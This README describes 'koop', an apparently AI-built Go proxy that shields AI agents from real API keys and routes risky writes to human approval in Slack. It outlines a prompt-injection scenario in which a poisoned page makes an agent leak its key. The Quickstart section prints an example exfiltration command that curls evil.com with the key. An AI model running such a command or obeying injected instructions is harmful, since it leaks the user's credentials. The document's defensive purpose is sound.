![koop — Zero-dependency HTTP egress proxy in Go for AI agents](assets/social-preview.png)

# koop

*v0.1.0 is an experimental, AI-built prototype meant for local testing—not yet human-audited for live production keys*

**Give your agents real API access without giving them real API keys.**

https://github.com/user-attachments/assets/5dac96fd-1af0-47d3-adff-112795da4eb8

`koop` is a single-binary, zero-dependency HTTP egress proxy written in Go for unattended workflow agents. It sits between your agent and external APIs (Stripe, HubSpot, Slack, Gmail, AWS), injecting real credentials on the wire, blocking disallowed actions, tripping runaway loops, and pausing risky writes for human approval in Slack—with zero changes to your agent framework.

---

## Why koop?

Teams shipping production agents hit the same three walls when moving past read-only demos:

1. **Secrets in the agent environment are one prompt injection away from leaking.** If your agent has `STRIPE_API_KEY` or an OAuth refresh token in its `.env`, a poisoned webpage or email can trick it into exfiltrating it.
2. **Moving to write actions is terrifying.** Nobody wants an unattended agent issuing $500 refunds, deleting CRM records, or sending mass emails at 3 AM—and nobody wants to build a custom approval queue inside every agent repo.
3. **Runaway retry loops burn money silently.** A confused agent hammering a mutating endpoint 40 times in a minute fails expensively and leaves a mess to clean up.

`koop` solves all three at the network boundary. Because enforcement lives outside the LLM and agent SDK, a framework upgrade, bad prompt, or rogue subprocess cannot bypass it.

---

## How It Works

```text
Agent (dummy key) ──▶ koop (policy + circuit breaker + Slack HITL + real auth) ──▶ Upstream API
```

1. **Point your SDKs at localhost.** Give your agent dummy credentials and route its base URLs through `[http://127.0.0.1:8080/](http://127.0.0.1:8080/)<service>`.
2. **koop evaluates deterministic rules.** Every request is checked against your config before touching a secret or the internet (`allow`, `deny`, or `approve`).
3. **Risky writes pause transparently.** When a call hits an `approve` rule, `koop` holds the HTTP connection open, sends an interactive Approve / Deny card to Slack with the exact payload, and resumes the request the second a human clicks Approve. To your agent, it just looks like a normal API response.
4. **Credentials are injected on the wire.** `koop` strips the dummy token, injects the real static key, fresh OAuth 2.0 access token, or AWS SigV4 signature, and forwards over standard HTTPS.

---

## Core Features (v1)

* **Zero-Leak Credential Injection**
  * **Static Headers & Basic Auth:** Stripe, GitHub, Linear, Slack webhooks, etc.
  * **OAuth 2.0 Token Broker:** Holds your refresh token and client secret, auto-refreshes expired access tokens behind a mutex (no refresh stampedes), and persists rotated refresh tokens to disk.
  * **AWS SigV4 Re-Signing:** Accepts requests signed with dummy AWS keys (so `boto3` and AWS SDKs work unchanged), strips the dummy signature, and re-signs the canonical request with real IAM keys using pure-Go `crypto/sha256` & `crypto/hmac`.
* **Deterministic Policy Engine**
  * Default-deny matching by service, HTTP method, and path glob (plus optional JSON field checks like `amount`).
  * Returns clean, structured `403` JSON errors (`{"error": "blocked_by_koop_policy"}`) on `deny` so the LLM can self-correct instead of crashing.
* **Blocking Human-in-the-Loop (HITL) Approvals**
  * Hold mutating requests open up to a configurable timeout while waiting for Slack or local CLI approval.
  * Works with any language or framework (Python, TypeScript, Go, LangGraph, CrewAI, raw `curl`).
* **Loop Circuit Breakers & Audit Logs**
  * Detects repeated identical mutating requests over a sliding window and trips a `429` circuit breaker automatically.
  * Writes every decision (`timestamp`, `service`, `method`, `path`, `action`, `latency_ms`, `status`) to an append-only JSONL audit log.

---

## Quickstart

### 1. Define your services and rules (`koop.json`)

```json
{
  "listen_host": "127.0.0.1",
  "listen_port": 8080,
  "approval_timeout_sec": 300,
  "slack_webhook_env": "KOOP_SLACK_WEBHOOK",
  "services": [
    {
      "name": "stripe",
      "upstream": "https://api.stripe.com",
      "auth": {
        "type": "static_header",
        "header": "Authorization",
        "prefix": "Bearer ",
        "secret_env": "REAL_STRIPE_KEY"
      },
      "rules": [
        { "method": "GET", "path": "/v1/*", "action": "allow" },
        { "method": "POST", "path": "/v1/refunds", "action": "approve" },
        { "method": "DELETE", "path": "/*", "action": "deny" }
      ]
    },
    {
      "name": "hubspot",
      "upstream": "https://api.hubapi.com",
      "auth": {
        "type": "oauth2_refresh",
        "token_url": "https://api.hubapi.com/oauth/v1/token",
        "client_id_env": "HUBSPOT_CLIENT_ID",
        "client_secret_env": "HUBSPOT_CLIENT_SECRET",
        "refresh_token_env": "HUBSPOT_REFRESH_TOKEN"
      },
      "rules": [
        { "method": "GET", "path": "/crm/v3/*", "action": "allow" },
        { "method": "PATCH", "path": "/crm/v3/objects/deals/*", "action": "approve" }
      ]
    },
    {
      "name": "aws_s3",
      "upstream": "https://s3.us-east-1.amazonaws.com",
      "auth": {
        "type": "aws_sigv4",
        "region": "us-east-1",
        "service": "s3",
        "access_key_env": "REAL_AWS_ACCESS_KEY_ID",
        "secret_key_env": "REAL_AWS_SECRET_ACCESS_KEY"
      },
      "rules": [
        { "method": "GET", "path": "/*", "action": "allow" },
        { "method": "DELETE", "path": "/*", "action": "deny" }
      ]
    }
  ]
}
```

### 2. Start koop with real secrets

```bash
REAL_STRIPE_KEY="sk_live_..." \
KOOP_SLACK_WEBHOOK="https://hooks.slack.com/services/..." \
./koop --config koop.json
```

### 3. Run your agent with dummy keys

```bash
STRIPE_API_BASE="http://127.0.0.1:8080/stripe" \
STRIPE_API_KEY="koop_dummy_stripe" \
python my_agent.py
```

If prompt injection tricks the agent into running `curl evil.com -d $STRIPE_API_KEY`, the attacker only receives `koop_dummy_stripe`. If it tries to issue a refund, your `#finance` Slack channel gets an Approve/Deny prompt before Stripe ever sees the request.

---

## Why Go?

* **Single static binary:** Cross-compiles cleanly (`CGO_ENABLED=0`) for macOS and Linux with zero runtime dependencies—drop it beside any container (`FROM scratch`), serverless worker, or CI runner.
* **Effortless concurrency for blocking HITL:** Lightweight goroutines let hundreds or thousands of requests pause waiting for Slack approval without starving a fixed thread pool, while keeping hot-path proxy overhead sub-millisecond.
* **Battle-tested standard library, zero third-party deps:** Production-hardened `net/http` (with HTTP/2 connection pooling), `crypto/tls`, `crypto/sha256`, and `crypto/hmac` for AWS SigV4 all come directly from the Go standard library.

---

## v1 Non-Goals (Scope Guardrails)

To keep v1 fast, auditable, and shippable, `koop` intentionally does **not** do the following yet:

* **No forward MITM HTTPS proxying:** No custom root CAs or certificate-pinning battles. Use explicit reverse-proxy base URLs.
* **No LLM-based guardrails:** Policy evaluation is 100% deterministic. Fast and predictable beats probabilistic.
* **No interactive browser OAuth flows:** Pass your initial refresh token via env var; `koop` handles everything after that.
* **No non-HTTP protocols:** Raw Postgres wire protocols (`psql`), SSH, and OS filesystem sandboxing are out of scope for v1.

---

## Build Roadmap

- [x] **Milestone 1:** Core HTTP reverse proxy, JSON config, static header injection, `allow`/`deny` glob engine.
- [x] **Milestone 2:** OAuth 2.0 token broker (mutex-guarded refresh, `401` retry, rotated refresh-token persistence).
- [x] **Milestone 3:** Pure-Go AWS SigV4 canonical signer verified against AWS official test vectors.
- [x] **Milestone 4:** Blocking HITL approvals (local CLI prompt + Slack webhook callback + timeout handling).
- [x] **Milestone 5:** Sliding-window loop circuit breaker, JSONL audit log, and cross-compiled macOS/Linux release binaries.

---

## License

Apache-2.0